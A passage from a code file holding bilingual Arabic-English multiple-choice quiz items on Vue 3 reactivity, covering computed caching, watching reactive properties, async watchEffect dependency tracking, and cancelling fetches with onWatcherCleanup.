        explanationAr:
          "تتجنّب `computed()` إعادة الحساب المكلف عند كل تصيير غير ذي صلة بفضل التخزين المؤقت المرتبط بالتبعيات التفاعلية.",
        explanationEn:
          "`computed()` avoids redundant work on unrelated re-renders by caching its output until a tracked dependency changes.",
      },
      {
        questionAr:
          "كيف تراقب خاصية واحدة `filters.category` داخل كائن `reactive` باستخدام `watch()` بشكل صحيح؟",
        questionEn:
          "How do you correctly watch a single property `filters.category` on a `reactive` object using `watch()`?",
        optionsAr: [
          "`watch(filters.category, callback)` مباشرةً",
          "`watch(() => filters.category, callback)` باستخدام دالة getter",
          "`watch('filters.category', callback)` كسلسلة نصية",
          "لا يمكن مراقبة خصائص `reactive` إلا عبر `v-model`",
        ],
        optionsEn: [
          "`watch(filters.category, callback)` directly",
          "`watch(() => filters.category, callback)` using a getter function",
          "`watch('filters.category', callback)` as a string path",
          "Reactive properties can only be observed via `v-model`",
        ],
        answer: 1,
        explanationAr:
          "تمرير `filters.category` مباشرةً يمرّر القيمة النصية الحالية فقط، بينما تسمح دالة الـ getter لـ Vue بتتبّع قراءة الخاصية عبر الـ `Proxy`.",
        explanationEn:
          "Passing `filters.category` directly passes a static string value; wrapping it in a getter lets Vue track the Proxy property read.",
      },
      {
        questionAr:
          "ماذا يحدث إذا قرأت `page.value` بعد عبارة `await` داخل `watchEffect(async () => { ... })` دون قراءتها قبل `await`؟",
        questionEn:
          "What happens if you read `page.value` only after an `await` inside `watchEffect(async () => { ... })`?",
        optionsAr: [
          "يتتبّعها Vue تلقائيًا ويعيد تشغيل المراقب عند تغيّر `page`",
          "تتحوّل `page` تلقائيًا إلى `readonly()`",
          "لا تُسجَّل `page` كتبعية نشطة ولن يعيد تغيّرها تشغيل `watchEffect`",
          "يمنع TypeScript ترجمة الملف بوجود `async`",
        ],
        optionsEn: [
          "Vue tracks it automatically and re-runs the effect when `page` changes",
          "`page` is automatically converted to `readonly()`",
          "`page` is NOT tracked as a dependency, so later changes to `page` will not re-run the effect",
          "TypeScript forbids `async` callbacks inside `watchEffect`",
        ],
        answer: 2,
        explanationAr:
          "تتتبّع Vue التبعيات في `watchEffect` خلال التنفيذ المتزامن فقط قبل أول `await`.",
        explanationEn:
          "`watchEffect` only records reactive reads executed synchronously before the first `await`.",
      },
      {
        questionAr:
          "لماذا نستخدم `onWatcherCleanup()` (في Vue 3.5+) مع `AbortController` عند تنفيذ `fetch` داخل مراقب؟",
        questionEn:
          "Why should you pair `onWatcherCleanup()` (Vue 3.5+) with `AbortController` when running `fetch` inside a watcher?",
        optionsAr: [
          "لإلغاء الطلبات المتقادمة قبل إعادة التشغيل أو إلغاء التركيب، مما يمنع حالات السباق وعرض بيانات قديمة",
          "لتحويل الطلب من `GET` إلى `POST` تلقائيًا",
          "لزيادة حجم التخزين المؤقت في `computed()`",
          "لتعطيل تهريب HTML في القالب",
        ],
        optionsEn: [
          "To cancel stale in-flight requests before re-runs or unmount, preventing race conditions and stale data overwrites",
          "To automatically convert `GET` requests into `POST` requests",
          "To increase the cache size of `computed()` properties",
          "To disable HTML escaping inside templates",
        ],
        answer: 0,
        explanationAr:
          "تضمن `onWatcherCleanup()` استدعاء `controller.abort()` تلقائيًا للطلبات السابقة التي لم تكتمل، فتمنع وصول رد قديم فوق الحالة الأحدث.",
        explanationEn:
          "`onWatcherCleanup()` guarantees `controller.abort()` cancels superseded requests automatically so stale responses cannot overwrite newer state.",
      },
    ],
  },
];
